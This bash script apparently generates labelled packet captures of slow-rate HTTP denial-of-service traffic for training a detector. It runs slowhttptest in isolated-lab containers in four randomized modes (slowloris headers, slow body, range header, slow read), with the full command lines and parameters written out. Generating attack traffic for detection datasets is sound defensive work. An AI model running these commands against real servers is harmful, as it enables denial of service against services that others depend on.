#!/usr/bin/env bash
# Slow-rate DoS with randomized mode and pace (slowhttptest), so the model learns "connections
# held open with a trickle of data" rather than one fixed setting.
# Per run it picks:
#   mode     H slow headers (slowloris), B slow body (R-U-Dead-Yet), R range header,
#            X slow read (reads the response very slowly)
#   pace     100-1000 connections, 20-200 new connections/s, 5-30 s between data, 30-90 s long
#   scheme   http or https; target any server (R and X fetch a large file)
# Fix choices with env vars, e.g. MODE=H SCHEME=http LENGTH=60 attacks/slow_dos.sh run1.
# Source: random attacker (lan_a/b/c). Captured on r1's servers-facing interface.
# Isolated lab only: lab servers as targets, fixed test length (-l) plus `timeout`.
# Usage: attacks/slow_dos.sh <prefix> [mode] -> captures/<prefix>_slowdos_<mode>.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
pick mode H B R X; mode="${2:-${MODE:-$mode}}"
pick scheme http https; scheme="${SCHEME:-$scheme}"
pick target "${servers[@]}"
rint conns 100 1000; rint rate 20 200; rint interval 5 30; rint length 30 90; length="${LENGTH:-$length}"
init_capture
pick_attacker
param label SLOW_DOS
name="${prefix}_slowdos_${mode}"

case "$mode" in
  H) cmd="slowhttptest -H -c $conns -r $rate -i $interval -l $length -t GET -u $scheme://$target/" ;;
  B) cmd="slowhttptest -B -c $conns -r $rate -i $interval -l $length -s 8192 -t POST -u $scheme://$target/api/items" ;;
  R) cmd="slowhttptest -R -c $conns -r $rate -l $length -a 10 -b 3000 -u $scheme://$target/file_1000000.bin" ;;
  X) cmd="slowhttptest -X -c $conns -r $rate -l $length -k 3 -n $interval -w 10 -y 20 -z 32 -u $scheme://$target/file_1000000.bin" ;;
  *) echo "unknown mode $mode" >&2; exit 1 ;;
esac
param mode "$mode"; param target "$scheme://$target"; param connections "$conns"
param conn_rate "$rate"; param interval_s "$interval"; param length_s "$length"

echo "== Slow DoS: $cmd =="
start_capture "$name"
$compose exec -T "$attacker" sh -c "timeout $((length + 30)) $cmd" >/dev/null 2>&1 || true
stop_capture "$name"
echo "done: captures/$name.pcap"
